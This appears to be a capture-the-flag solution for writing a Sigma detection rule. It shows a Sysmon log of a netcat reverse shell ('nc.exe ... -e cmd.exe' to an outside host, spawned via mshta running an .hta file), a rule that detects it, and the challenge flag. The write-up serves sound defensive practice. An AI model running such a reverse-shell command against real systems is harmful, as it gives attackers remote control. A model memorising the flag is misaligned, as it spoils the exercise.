## Attack Log

```bash
{
  "CommandLine": "C:/Users/victim/AppData/Local/Temp/nc.exe huntmeplz.com 4444 -e cmd.exe",
  "Company": "-",
  "CurrentDirectory": "C:/Users/victim/Downloads/",
  "Description": "-",
  "EventID": 1,
  "FileVersion": "-",
  "Hashes": "MD5=523613A7B9DFA398CBD5EBD2DD0F4F38,SHA256=3E59379F585EBF0BECB6B4E06D0FBBF806DE28A4BB256E837B4555F1B4245571,IMPHASH=567531F08180AB3963B70889578118A3",
  "Image": "C:/Users/victim/AppData/Local/Temp/nc.exe",
  "IntegrityLevel": "Medium",
  "LogonGuid": "{4bbef3ae-81e4-630c-b94b-100000000000}",
  "LogonId": "0x104bb9",
  "OriginalFileName": "-",
  "ParentCommandLine": "C:/Windows/SysWOW64/mshta.exe C:/Users/victim/Downloads/update.hta",
  "ParentImage": "C:/Windows/SysWOW64/mshta.exe",
  "ParentProcessGuid": "{4bbef3ae-cbcf-630c-010f-000000000e00}",
  "ParentProcessId": "8820",
  "ParentUser": "SIGHUNT/victim",
  "ProcessGuid": "{4bbef3ae-cbcf-630c-040f-000000000e00}",
  "ProcessId": "6688",
  "Product": "-",
  "RuleName": "-",
  "TerminalSessionId": "2",
  "User": "SIGHUNT/victim",
  "UtcTime": "2022-08-29 14:23:11.434",
  "id": "evt_nc_preview"
}
```
##  Sigma Rule (Static Header)
```bash
title: Command and Control - Step 2
description: Command and control via netcat
status: experimental
tags:
    - attack.command_and_control
    - attack.t1095
logsource:
    product: windows
    service: sysmon
```
## Detection
```bash
detection:
    selection:
        Image|contains: 'nc.exe'
        CommandLine|endswith: 'cmd.exe'
        Hashes|contains: 'MD5'
        EventID|contains : '1'
    condition: selection
```

## Flag
```bash
THM{cl4ss1c_n3tc4t_r3vs}
```
